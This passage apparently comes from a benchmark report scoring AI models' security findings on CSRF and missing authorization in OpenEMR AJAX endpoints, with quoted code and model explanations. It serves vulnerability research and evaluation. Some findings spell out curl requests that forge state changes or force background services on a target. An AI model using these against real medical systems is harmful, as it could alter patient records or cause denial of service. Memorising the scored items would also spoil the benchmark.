CSRF / broken access control Forged request (CSRF) processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']); a state-changing POST (insert/update/delete in amc_misc_data) runs with no CSRF token and no in-file authorization; an attacker can forge a request from a logged-in session and set an arbitrary patient_id/object_id to alter AMC tracking data for any patient.
```

**r1:glm:** found (file + kind). line 23

```
CSRF Forged request (CSRF)     processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']); This request adds, removes or completes AMC tracking entries for a patient and no CSRF token is verified, so a third-party page can submit this POST with a signed-in user's session to alter that data.
```

**deepseek-t1:** found (file + kind). B1163-P1-R1, line 23

```
security ```php
    processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']);
```
The function is called using unvalidated `$_POST` data without any authorization check to ensure the current user is allowed to manipulate the specified patient's AMC data or the specified AMC rule. Any authenticated user could modify or delete AMC data for any patient by manipulating POST parameters.

How to check: There is no check for user roles, patient access permissions, or CSRF token validation before invoking `processAmcCall`. A developer can verify by logging in as a user with limited privileges and sending crafted POST requests to this endpoint to modify another patient's data.
```

**glm:** found (file + kind). B1163-P1-R1, line 19-23

```
security ```
if (!(empty($_POST['amc_id'])) &&
     !(empty($_POST['complete'])) &&
     !(empty($_POST['mode'])) &&
     !(empty($_POST['patient_id'])) ) {
    processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']);
```
This AJAX endpoint takes all of its parameters directly from POST and calls `processAmcCall()`, which performs INSERT/UPDATE/DELETE operations on the `amc_misc_data` table. There is no visible CSRF token check, no capability/authorization check that the logged-in user is allowed to modify AMC tracking data for arbitrary patient IDs, and no validation that `amc_id`, `mode`, `patient_id`, `object_category`, `object_id`, or `date_created` are well-formed values. An attacker (or a CSRF-forged request from an authenticated browser session) could add, remove, complete, or uncomplete AMC tracking rows for any patient, or inject unexpected values into the table. To verify by hand: check `interface/globals.php` and the surrounding framework for whether session/CSRF checks are enforced globally before this file runs; if they are not, this endpoint is directly abusable. I need the file `interface/globals.php` to confirm whether authentication and CSRF protections are applied globally.
```

**deepseek-t1-asks1:** found (file + kind). B815-P1-R1, line 23

```
security processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']);
There is no CSRF (Cross-Site Request Forgery) protection token validation in this code. The file accepts POST requests and processes them without checking for a CSRF token. An attacker could craft a malicious page that sends a POST request to this file to manipulate AMC data if the victim is logged in. The interface/globals.php might include CSRF protection in some implementations, but there's no explicit CSRF token check in this file. A developer should verify that CSRF protection is properly implemented and validated before processing the request, or add explicit CSRF token validation.
```

**glm-asks1:** found (file + kind). B1164-P1-R1, line 19-23

```
security ```php
if (!(empty($_POST['amc_id'])) &&
     !(empty($_POST['complete'])) &&
     !(empty($_POST['mode'])) &&
     !(empty($_POST['patient_id'])) ) {
    processAmcCall($_POST['amc_id'], $_POST['complete'], $_POST['mode'], $_POST['patient_id'], $_POST['object_category'], $_POST['object_id'], $_POST['date_created']);
}
```
This AJAX endpoint takes amc_id, mode, patient_id, object_category and object_id straight from POST with no authentication/authorization check (no acl_check, no session/user validation beyond what globals.php does) and no validation of values before passing them to processAmcCall. Any authenticated (or possibly unauthenticated, depending on globals.php session handling) user can call this endpoint for any patient_id and toggle/complete AMC tracking items, corrupting Meaningful Use data for arbitrary patients. There is also no CSRF token, so a cross-site request could do the same. A developer can check by sending a crafted POST (curl -X POST with amc_id=patient_edu_amc&complete=true&mode=add&patient_id=<other patient>) while logged in as a low-privilege user and confirming the AMC row changes; also inspect processAmcCall in library/amc.php for whether it validates amc_id/mode/patient_id — that file was not provided and is needed to confirm the full impact.
```

## 36. 7.0: Forged request (CSRF)

- File: `library/ajax/ccr_import_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 32

```
state-changing request with no CSRF protection Forged request (CSRF)     $doc_id = $_REQUEST["document_id"]; The endpoint imports data into audit tables and marks the document imported, guarded only by the session cookie with no CSRF token; a third-party page can auto-submit this GET/POST while an OpenEMR user is logged in.
```

**deepseek-t1:** not found

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 37. 7.0: Forged request (CSRF)

- File: `library/ajax/code_attributes_ajax.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B1165-P1-R1, line 97-117

```
security ```php
$pricelevel = isset($_GET['pricelevel']) ? $_GET['pricelevel'] : '';
```
The entire script takes attacker-controlled GET parameters (`pricelevel`, `list`, `codetype`, `code`, `selector`) and passes them into database queries and into echoed JavaScript, with no CSRF token and no authorization/ACL check of its own. The file relies on whatever `interface/globals.php` does (session setup), but nothing here verifies the user is allowed to look up codes/prices, and the endpoint is callable cross-site from any page the user's browser visits (a GET request that returns JavaScript). An unauthenticated or low-privilege attacker can enumerate codes, prices, and warehouse inventory data via the `list` parameter (line 101-111 loops over arbitrary code strings). Check by hand: request this URL without a valid session or with a forged cross-site request and observe whether data is returned.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B432-P1-R1, line 99-111

```
security ```php
if (!empty($_GET['list'])) {
  // This case supports packages of codes.
    $arrcodes = explode('~', $_GET['list']);
    foreach ($arrcodes as $codestring) {
        if ($codestring === '') {
            continue;
        }
        $arrcode = explode('|', $codestring);
        $codetype = $arrcode[0];
        list($code, $modifier) = explode(":", $arrcode[1]);
```
If a `~`-separated element has no `|` (malformed `list` parameter), `$arrcode[1]` is undefined, causing a PHP notice and `explode(":", null)` behavior (deprecated/error in PHP 8+), potentially aborting the loop mid-way and returning partial/failed output. There is no authentication/authorization check visible in this file beyond what `interface/globals.php` performs; assuming globals.php enforces session auth, the endpoint still lets any authenticated user query arbitrary code/price info, which may be acceptable but worth confirming. Developer check: request `code_attributes_ajax.php?list=CPT4` (no pipe) and observe the notice/error; also confirm `interface/globals.php` enforces authentication for ajax endpoints — I need `interface/globals.php` to verify session/auth enforcement and CSRF posture for this AJAX endpoint — name it and one sentence why: to confirm this endpoint requires an authenticated session before processing request parameters.
```

## 38. 7.0: Forged request (CSRF)

- File: `library/ajax/collect_new_report_id.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 29

```
state-changing request without CSRF protection Forged request (CSRF) echo bookmarkReportDatabase(); This AJAX endpoint writes a new row to the report_results table but performs no CSRF token verification, so a signed-in user could be coerced into creating report entries via a cross-site request.
```

**r1:glm:** found (file + kind). line 29

```
state-changing request with no CSRF protection Forged request (CSRF) echo bookmarkReportDatabase(); Requesting this endpoint inserts a new bookmark row into report_results; it is guarded only by the session cookie with no CSRF token, so a third-party page can trigger the insert in a logged-in user's browser (impact: spurious report rows).
```

**deepseek-t1:** not found

**glm:** found (file + kind). B1166-P1-R1, line 25-29

```
security ```
require_once(dirname(__FILE__) . "/../../interface/globals.php");
require_once(dirname(__FILE__) . "/../report_database.inc");

//  Collect/bookmark a new report id in report_results sql table and send it back.
echo bookmarkReportDatabase();
```
This AJAX endpoint includes interface/globals.php and then unconditionally writes to the database and echoes the new report id, with no visible authentication or authorization check (no auth check such as the standard OpenEMR gacl/auth guard, and no CSRF token check). Any unauthenticated or CSRF-driven request can create rows in report_results. Because ids are allocated via MAX+1 (see library/report_database.inc lines 100-105), an attacker repeatedly hitting this endpoint can also inflate the report id counter. To confirm, I need the file interface/globals.php to verify whether it performs session authentication and CSRF validation for AJAX scripts; if it does not, this endpoint is callable by anyone with the URL. A developer can check by logging out (or using a fresh incognito session) and requesting this script directly with curl; if it returns a number, the endpoint is unprotected.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1184-P1-R1, line 25-29

```
security ```php
require_once(dirname(__FILE__) . "/../../interface/globals.php");
require_once(dirname(__FILE__) . "/../report_database.inc");

//  Collect/bookmark a new report id in report_results sql table and send it back.
echo bookmarkReportDatabase();
```
This AJAX endpoint performs a state-changing database write (`bookmarkReportDatabase()` inserts/updates a row in `report_results`, per `library/report_database.inc`, not provided) and echoes the new id, with no CSRF token check, no ACL/role check, and no output validation. Any authenticated session that reaches this URL (including via CSRF from an attacker page, since no token is required) can create unbounded report rows — a write-primitive and a mild resource-exhaustion vector (repeated requests create unlimited rows). It also does not restrict which report types may be booked, so the id could be paired with `execute_pat_reminder.php` or other report executors. A developer can verify by curling the endpoint with a valid session cookie twice and observing two new `report_results` rows, and by reviewing `library/report_database.inc` for the write and for any permission logic (I need that file to confirm `bookmarkReportDatabase()` itself does no checks). The endpoint should require a CSRF token and an appropriate ACL before writing.
```

## 39. 7.0: Forged request (CSRF)

- File: `library/ajax/dated_reminders_counter.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1009-P1-R1, line 34

```
security $activeMessages = getPnotesByUser("1", "no", $_SESSION['authUser'], true);
This AJAX endpoint relies on interface/globals.php for authentication/authorization; there is no explicit ACL check that the caller has permission to view messages, and the endpoint is POSTable by any authenticated session (and CSRF-able since no token is checked) to enumerate message counts for the session user. A developer can check by calling the endpoint with curl using a low-privilege session cookie and observing the response. I need interface/globals.php to confirm whether it enforces auth on AJAX entry points.
```

## 40. 7.0: Forged request (CSRF)

- File: `library/ajax/document_helpers.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** found (file + kind). B1168-P1-R3, line 24-26

```
security ```php
require_once(dirname(__FILE__) . "/../../interface/globals.php");

$term = isset($_GET["term"]) ? filter_input(INPUT_GET, 'term') : '';
```
This is an AJAX endpoint that includes `interface/globals.php` but never performs any authentication or authorization check (no `authCheck`, no session validation, no CSRF token). Anyone who can reach this URL can call it. The endpoint then queries and returns the full patient list (patient names and internal `pid` identifiers) matching any search term, including an empty term which returns the entire patient roster. In a medical records system this is a serious unauthorized disclosure of protected health information (PHI). The `$GLOBALS['pid']` comparison on line 38 also implies session state is expected, yet no session guard is enforced before reading it.

How to check by hand: request the URL directly from a fresh browser session (or curl without cookies), e.g. `curl "https://<host>/interface/modules/.../document_helpers.php?term=a"`; the JSON patient list is returned without logging in. Compare with other OpenEMR AJAX endpoints that call `authCheck` or verify `$_SESSION['authUserID']`.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B819-P1-R1, line 26

```
security $term = isset($_GET["term"]) ? filter_input(INPUT_GET, 'term') : '';
This file includes interface/globals.php (line 24) but never sets $ignoreAuth, so authentication is enforced... however there is no CSRF token check and no authorization check: any logged-in user (regardless of ACL/role) can call this AJAX endpoint and enumerate the entire patient list by name. Worse, the endpoint is reachable with no session at all if any include chain fails to authenticate (see globals.php line 566: include_once("$srcdir/auth.inc") is only included when !$ignoreAuth; if auth.inc or the session check is bypassed/misconfigured, this endpoint dumps patient data). The patient search returns pid plus full first/last name for every matching patient, which is protected health information. A developer can verify by requesting library/ajax/document_helpers.php?term=a with a low-privilege or no session and observing patient names returned.
```

## 41. 7.0: Forged request (CSRF)

- File: `library/ajax/drug_autocomplete/search.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** not found

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B820-P1-R1, line 12

```
security ```php
require_once('../../../interface/globals.php');
```
This AJAX endpoint relies solely on globals.php's auth include; there is no explicit authorization check that the current user may access drug pricing data. Combined with the `$ignoreAuth` mechanism (globals.php lines 560-568), any script that can be coaxed into setting those flags — or any misconfiguration of portal globals — exposes this endpoint. Even with auth, there is no CSRF protection on a state-reading GET endpoint (low impact). A developer can check by requesting this endpoint with a valid low-privilege or no session and observing whether data is returned.
```

## 42. 7.0: Forged request (CSRF)

- File: `library/ajax/drug_screen_completed.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 38

```
Missing CSRF protection on state-changing request Forged request (CSRF)        sqlStatement("UPDATE patient_tracker SET " . This POST-driven endpoint writes to the patient_tracker table (flags a drug screen as complete), but accepts the request with no CSRF token, so a malicious page can make an authenticated user's browser alter tracker data.
```

**r1:glm:** found (file + kind). line 38

```
CSRF on state-changing request Forged request (CSRF) sqlStatement("UPDATE patient_tracker SET " . The file updates patient_tracker from a plain POST and contains no CSRF token verification; interface/globals.php only enforces login, not a token. An attacker site can submit a form using the victim's session cookie and flip drug_screen_completed for any tracker id.
```

**deepseek-t1:** found (file + kind). B1170-P1-R1, line 32-34

```
security ```php
if ($_POST['testcomplete'] =='true') {
```
The code processes POST data from a web request without verifying that the user is authenticated or authorized. Direct access to this AJAX endpoint could allow an attacker to modify drug screen status values in the `patient_tracker` table. Additionally, there's no CSRF token validation, so a malicious site could trigger this request if a user is logged in.
```

**glm:** found (file + kind). B1170-P1-R1, line 29-40

```
security ```
require_once("../../interface/globals.php");

$drugval = '0';
if ($_POST['testcomplete'] =='true') {
    $drugval = '1';
}

$tracker_id = $_POST['trackerid'];
if ($tracker_id != 0) {
       sqlStatement("UPDATE patient_tracker SET " .
           "drug_screen_completed = ? " .
           "WHERE id =? ", array($drugval,$tracker_id));
}
```
This AJAX endpoint includes globals.php (which in OpenEMR sets up the session but does not itself enforce authentication or CSRF checks for library/ajax scripts) and then immediately performs a database write using unvalidated POST input. There is no call to any auth check (e.g., the standard OpenEMR pattern of including auth.inc or verifying the session user) and no CSRF token validation. An unauthenticated attacker (or a CSRF'd logged-in user) can flip `drug_screen_completed` to 1 or 0 for any tracker id, falsifying clinical drug-screen records. The SQL itself is parameterized (good), so the flaw is missing auth/CSRF, not injection. A developer can verify by requesting this URL directly in a fresh browser session (no login) with POST fields `testcomplete=true` and `trackerid=1` and observing the row change in `patient_tracker`; the fix pattern used elsewhere in OpenEMR (e.g., other files in library/ajax that include `../../interface/globals.php` followed by an auth check) can be compared. Related file needed: interface/globals.php, to confirm whether it performs any session/authentication enforcement for ajax callers.
```

**deepseek-t1-asks1:** found (file + kind). B1228-P1-R1, line 36

```
security ```php
$tracker_id = $_POST['trackerid'];
```

There's no CSRF protection on this AJAX endpoint. An attacker could potentially submit a forged request to update drug screen completion status for a patient if the victim visits a malicious page that submits this request.
```

**glm-asks1:** found (file + kind). B1228-P1-R1, line 29-40

```
security require_once("../../interface/globals.php");

$drugval = '0';
...
$tracker_id = $_POST['trackerid'];
if ($tracker_id != 0) {
       sqlStatement("UPDATE patient_tracker SET " .
           "drug_screen_completed = ? " .
           "WHERE id =? ", array($drugval,$tracker_id));
}
This AJAX endpoint has no CSRF token check (OpenEMR's standard CsrfUtils::verifyCsrfToken is absent) and no authorization check: any authenticated session — or a forged cross-site request against one — can flip drug_screen_completed for any tracker id. It also does not validate that `$trackerid` is numeric before using it in the WHERE (parameterized, so no injection, but a non-numeric string silently matches nothing). Additionally, loose comparison `$tracker_id != 0` treats 'abc' != 0 as true in PHP 7 (string vs int comparison), so garbage input still triggers a query. Check by posting trackerid=1&testcomplete=true from a page on another origin without a CSRF token and confirming the DB row changes; also confirm no session/ACL check exists by reviewing globals.php's scope for this file.
```

## 43. 7.0: Forged request (CSRF)

- File: `library/ajax/execute_background_services.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** found (file + kind). B1171-P1-R3, line 107-115

```
security ```php
$single_service = isset($_REQUEST['background_service']) ? $_REQUEST['background_service'] : '';
    $force = (isset($_REQUEST['background_force']) && $_REQUEST['background_force']);

    $sql = 'SELECT * FROM background_services WHERE ' . ($force ? '1' : 'execute_interval > 0');
    if ($single_service!="") {
        $services = sqlStatementNoLog($sql.' AND name=?', array($single_service));
```

The `$force` and `$single_service` values come from `$_REQUEST` without any authentication or authorization check. When called via Ajax (line 58), the script doesn't check if the user is properly authenticated or has sufficient privileges to execute background services. An unauthenticated or low-privileged user could potentially invoke this script through an Ajax request and force execution of background services, modify service timing, or cause denial of service by repeatedly executing services. The script only sets `$ignoreAuth = 1` for cron jobs (line 62), but doesn't require authentication for Ajax calls. The function should verify that the requesting user is authenticated and authorized before executing services. The file also doesn't include any CSRF token validation. To check by hand: make an unauthenticated POST request to this script with `ajax=1&background_force=1&background_service=some_service` and observe that it executes the service without requiring login.
```

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1010-P1-R1, line 107-108

```
security ```php
$single_service = isset($_REQUEST['background_service']) ? $_REQUEST['background_service'] : '';
$force = (isset($_REQUEST['background_force']) && $_REQUEST['background_force']);
```
Service selection and the "force" flag are read from `$_REQUEST` (GET/POST/COOKIE) with no authentication or CSRF token and no allowlist; combined with the `$ignoreAuth` path above, an anonymous user can force any single service to run immediately, bypassing its `execute_interval` throttle (line 110: `WHERE '1'` when forced skips the interval filter, and line 128 skips the `NOW() > next_run` check). This enables trivial DoS by repeatedly forcing expensive services. Developer check: `curl "https://host/library/ajax/execute_background_services.php?background_service=<name>&background_force=1"` repeatedly and watch the target service run each time.
```

## 44. 7.0: Forged request (CSRF)

- File: `library/ajax/execute_cdr_report.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 46

```
state-changing request without CSRF protection Forged request (CSRF) if (!empty($_POST['execute_report_id'])) { This POST triggers heavy processing and DB writes; no CSRF token is verified, so a cross-site request can launch reports.
```

**r1:glm:** found (file + kind). line 46

```
CSRF on state-changing request Forged request (CSRF) if (!empty($_POST['execute_report_id'])) { The file runs a CDR report and stores results in the report_results table from a plain POST with no CSRF token verification, and interface/globals.php does not add one. A cross-site form from an attacker can launch the report with a logged-in user's session; since set_time_limit(0) makes these reports run for many minutes, this is also a resource-exhaustion vector.
```

**deepseek-t1:** found (file + kind). B1172-P1-R1, line 32

```
security session_write_close();

This line closes the session before any validation or authentication checks. While this improves performance, it means that session data can no longer be modified. More importantly, if this AJAX endpoint is accessible without proper authentication checks, an attacker could invoke it to run reports on patient data without proper authorization. The `globals.php` inclusion may perform authentication, but calling `session_write_close()` at this point means any security checks that would normally be in the session-based code (like CSRF tokens or permission checks that modify session state) may not work correctly.

To verify manually, check `interface/globals.php` to confirm that authentication is enforced before this file is included, and verify that no CSRF token validation occurs for this AJAX endpoint.
```

**glm:** not found

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 45. 7.0: Forged request (CSRF)

- File: `library/ajax/execute_pat_reminder.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** found (file + kind). line 47

```
state-changing request without CSRF protection Forged request (CSRF) if ($_POST['process_type'] == "process_send") { This POST can send messages to patients; no CSRF token is verified, so a cross-site request can trigger mass sending.
```

**r1:glm:** found (file + kind). line 46

```
state-changing POST with no CSRF protection Forged request (CSRF) if ((!empty($_POST['execute_report_id']) && !empty($_POST['process_type'])) && (($_POST['process_type'] == "process"  ) || ($_POST['process_type'] == "process_send"))) { This endpoint starts batch processing and, with process_send, emails patient reminders, but the file never verifies a CSRF token. A attacker page can make a logged-in staff browser POST here and trigger mass reminder processing/sending.
```

**deepseek-t1:** found (file + kind). B1173-P1-R2, line 46

```
security ```
if ((!empty($_POST['execute_report_id']) && !empty($_POST['process_type'])) && (($_POST['process_type'] == "process"  ) || ($_POST['process_type'] == "process_send"))) {
```
No CSRF token validation or authentication check. An attacker could potentially trigger the reminder processing functionality if they can get a logged-in user to visit a crafted page.
```

**glm:** found (file + kind). B1173-P1-R1, line 46

```
security ```
if ((!empty($_POST['execute_report_id']) && !empty($_POST['process_type'])) && (($_POST['process_type'] == "process"  ) || ($_POST['process_type'] == "process_send"))) {
```
This AJAX endpoint requires only `interface/globals.php` (line 25) and performs no explicit authorization or CSRF token check before launching a long-running, database-writing report (`update_reminders_batch_method` inserts/updates `report_results` and `patient_reminders`, and with `process_send` actually emails patients). Any authenticated low-privilege user (or any page the user's browser can be tricked into POSTing, i.e. CSRF) can trigger mass reminder processing/sending. `$_POST['execute_report_id']` is also passed unsanitized into `beginReportDatabase()`/`updateReportDatabase()` in library/report_database.inc (lines 121-211) — it is bound as a parameter so injection is limited, but an attacker can overwrite another report's rows by supplying its id. Check by POSTing to this endpoint from a session of a non-privileged user, and by POSTing from an external page without any token to confirm CSRF; also confirm whether globals.php enforces auth (need interface/globals.php to verify what access control, if any, is applied).
```

**deepseek-t1-asks1:** found (file + kind). B1185-P1-R1, line 46

```
security ```php
if ((!empty($_POST['execute_report_id']) && !empty($_POST['process_type'])) && (($_POST['process_type'] == "process"  ) || ($_POST['process_type'] == "process_send"))) {
```
There is no CSRF protection on this endpoint. An attacker could craft a malicious page that submits this form via AJAX or a simple POST request, tricking an authenticated admin user into unknowingly triggering batch reminder processing/sending. The developer should add a CSRF token validation or use OpenEMR's built-in CSRF protection mechanisms.
```

**glm-asks1:** found (file + kind). B1185-P1-R1, line 46

```
security if ((!empty($_POST['execute_report_id']) && !empty($_POST['process_type'])) && (($_POST['process_type'] == "process"  ) || ($_POST['process_type'] == "process_send"))) {

This AJAX endpoint has no authorization check of its own (no ACL/role verification beyond whatever globals.php does) and no CSRF token validation. Any authenticated (or, if globals.php permits, unauthenticated) user can POST process_type=process_send with an execute_report_id to trigger a batch job that sends patient reminders (SMS/email/voice) to potentially the entire patient population. A developer can verify by removing the referer/session from a POST request (e.g., curl with a valid PHP session cookie but no CSRF token) and observing that the batch job still executes.
```

## 46. 7.0: Forged request (CSRF)

- File: `library/ajax/facility_ajax_code.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** found (file + kind). B1174-P1-R3, line 37-40

```
security ```php
$pid=$_REQUEST['pid'];
$facility=$_REQUEST['facility'];
$date=$_REQUEST['date'];
$q=sqlStatement("SELECT pc_billing_location FROM openemr_postcalendar_events WHERE pc_pid=? AND pc_eventDate=? AND pc_facility=?", array($pid,$date,$facility));
```

The code directly accesses `$_REQUEST['pid']`, `$_REQUEST['facility']`, and `$_REQUEST['date']` without any authentication or authorization checks. This AJAX endpoint appears to be accessible without verifying that the user is authenticated or has permission to view patient data. An unauthenticated attacker could potentially enumerate patient IDs, dates, and facility IDs to retrieve billing location information. Additionally, there's no CSRF protection on this endpoint.

The developer should verify that:
1. This file is included in the authentication/authorization middleware or session checks
2. There are CSRF token validation mechanisms in place
3. The user has appropriate permissions to access the patient data being queried

The `sqlStatement` function does properly use parameterized queries to prevent SQL injection, so the query itself is safe from injection, but the access control issue remains critical.
```

**glm:** found (file + kind). B1174-P1-R1, line 37-39

```
security $pid=$_REQUEST['pid'];
$facility=$_REQUEST['facility'];
$date=$_REQUEST['date'];
The script takes pid, facility, and date directly from $_REQUEST with no authentication or authorization check visible in this file and no validation of the values. This is an AJAX endpoint that returns patient-related data (the billing location tied to a patient's calendar event), so any user who can reach the URL can query arbitrary patient IDs (pid) and enumerate which facility a patient's appointments are at, an information disclosure of PHI. Additionally, using $_REQUEST means the values can come from GET, POST, or COOKIE, widening the attack surface (e.g., a simple GET link or CSRF-style request from another page could trigger the query). The SQL itself uses bound parameters (line 40), so injection is not the issue here; the issue is missing access control and input validation. A developer can verify by requesting library/ajax/facility_ajax_code.php?pid=1&facility=1&date=2020-01-01 in a fresh browser session (or while logged in as a low-privilege/non-clinical user) and observing that patient appointment data is returned without an authorization check; they should also grep this file for any call to an auth/ACL function (none is present) and compare with other ajax endpoints that do call something like authCheck or the globals.php session enforcement.
```

**deepseek-t1-asks1:** found (file + kind). B825-P1-R1, line 37-41

```
security $pid=$_REQUEST['pid'];
	$facility=$_REQUEST['facility'];
	$date=$_REQUEST['date'];
	$q=sqlStatement("SELECT pc_billing_location FROM openemr_postcalendar_events WHERE pc_pid=? AND pc_eventDate=? AND pc_facility=?", array($pid,$date,$facility));
The code directly uses $_REQUEST without any input validation or sanitization before using the values in a SQL query. Although the query uses parameterized SQL with placeholders, the values are still not validated for type, format, or size. Additionally, there is no authentication check visible before this file executes - it relies on the inclusion of globals.php which may or may not enforce authentication depending on the caller's context. The lack of input validation could allow SQL injection if the SQL layer doesn't properly handle the parameters, and the lack of CSRF protection could allow unauthorized modification of facility billing data. A developer should verify that the sqlStatement function properly escapes parameters and that the caller sets $ignoreAuth before including globals.php.
```

**glm-asks1:** found (file + kind). B825-P1-R1, line 37-39

```
security $pid=$_REQUEST['pid'];
$facility=$_REQUEST['facility'];
$date=$_REQUEST['date'];
User-controlled request values are used directly in a database query. Although the query itself is parameterized (line 40), the values are not validated or authorized: any authenticated user (or unauthenticated user if auth is bypassed) can pass arbitrary pid/facility/date values and read out the billing location of any patient's appointment. More importantly, there is no CSRF token check on this AJAX endpoint, so a cross-site request could trigger it. A developer can confirm by calling the endpoint directly with crafted pid values and observing that data for other patients is returned without any ownership check.
```

## 47. 7.0: Forged request (CSRF)

- File: `library/ajax/facility_ajax_jav.inc.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found (no finding at all in this file)

**r1:glm:** not found (no finding at all in this file)

**deepseek-t1:** found (file + kind). B1175-P1-R2, line 37

```
security url: "../../../library/ajax/facility_ajax_code.php",
The URL is hardcoded, which may break if the application is installed in a subdirectory or if the relative path is incorrect. More critically, using a relative path could allow path traversal attacks if an attacker can influence the base URL. However, the main security concern is that the endpoint is fixed and doesn't include any CSRF token or session validation in the request itself. The script relies on `top.restoreSession()` to restore session, but it doesn't explicitly check if the request is legitimate (e.g., via CSRF token). This could lead to cross-site request forgery where an attacker tricks a user into triggering this AJAX call with malicious parameters. The developer should add CSRF protection to the AJAX request. Severity is medium, confidence medium because CSRF risk depends on how the server handles sessions.
```

**glm:** found (file + kind). B1175-P1-R2, line 36

```
security url: "../../../library/ajax/facility_ajax_code.php",

The JavaScript posts `pid`, `date`, and `facility` (values that come from the page and are user-influenced) to `library/ajax/facility_ajax_code.php` with no CSRF token included in the request. This file itself only defines the AJAX call, but the target endpoint must be checked: if `facility_ajax_code.php` does not verify a CSRF token or re-validate authorization, an attacker could craft a page that triggers this request on behalf of a logged-in user and change the billing facility for arbitrary patient IDs. To confirm, review `library/ajax/facility_ajax_code.php` for CSRF token validation (e.g., checking a token sent with the request) and for authorization checks on `pid`; also check how `facility` and `pid` are sanitized before being used in database queries there. I was not given `library/ajax/facility_ajax_code.php`, and I need it to determine whether this request is protected against CSRF and injection.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** not found

## 48. 7.0: Forged request (CSRF)

- File: `library/ajax/find_patients.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** not found

**deepseek-t1:** not found

**glm:** found (file + kind). B1176-P1-R1, line 17

```
security ```
require_once("../../interface/globals.php");
```
This file includes the global bootstrap but contains no visible authentication/authorization check (no `authCheck`, session role check, or CSRF token) before querying patient data (names, SSNs) and echoing results. If `interface/globals.php` does not enforce authentication for AJAX endpoints (file not provided), this endpoint allows unauthenticated users to probe for existing patient IDs, SSNs, and names (information disclosure / user enumeration of PHI). To verify, inspect `interface/globals.php` (need this file: it defines whether session auth and CSRF checks are applied globally to all including scripts) and/or issue a direct unauthenticated request to `library/ajax/find_patients.php?lname=a` and see whether a result is returned.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B827-P1-R1, line 17

```
security ```php
require_once("../../interface/globals.php");
```
The file includes `globals.php` without setting `$ignoreAuth`, so authentication should be enforced via `auth.inc` — but there is no CSRF token check and no authorization/ACL check in this file itself. Any authenticated user (including low-privilege or portal contexts, depending on how `auth.inc` and the ACL layer behave — `library/auth.inc` was not provided) can query the `patient_data` table by pubpid, SSN, and name. Given that SSN lookup is one of the features, an attacker with any valid session can enumerate patients by guessing SSNs. Verify by logging in as a minimally privileged user and calling this endpoint directly with an `ss` parameter; if it returns match results (or the "already exists" error, which itself confirms existence), the ACL check is missing. I would need `library/auth.inc` and the ACL/`formData` helper (`library/formdata.inc.php` / `library/sanitize.inc.php`) to confirm whether `formData('...', 'G', true)` strips or escapes input and whether auth is truly enforced.
```

## 49. 7.0: Forged request (CSRF)

- File: `library/ajax/graphs.php`
- The list says: These pages accept a request that changes something with no protection against a request forged by another site.

**r1:ds:** not found

**r1:glm:** found (file + kind). line 21

```
Missing CSRF protection Forged request (CSRF) $table = trim($_POST['table']); The endpoint acts on POST data with no CSRF token check in the file; it only returns graph data so impact is limited, but another site can post on behalf of a signed-in user with the patients med aco.
```

**deepseek-t1:** not found

**glm:** found (file + kind). B1178-P1-R2, line 21-23

```
security ```
$table = trim($_POST['table']);
$name = trim($_POST['name']);
$title = trim($_POST['title']);
```
User-controlled POST values are read with no CSRF token check, and `$table`/`$name` are later interpolated into SQL identifiers. The ACL check (`acl_check('patients','med')`) is the only gate; an authenticated user can be tricked via CSRF into querying arbitrary tables, and any table/column the user names is accepted as long as it exists (see below). A developer can confirm by checking that no CSRF token is validated anywhere in the file before the ACL check.
```

**deepseek-t1-asks1:** not found

**glm-asks1:** found (file + kind). B1168-P1-R1, line 21-23

```
security ```php
$table = trim($_POST['table']);
$name = trim($_POST['name']);
$title = trim($_POST['title']);
```
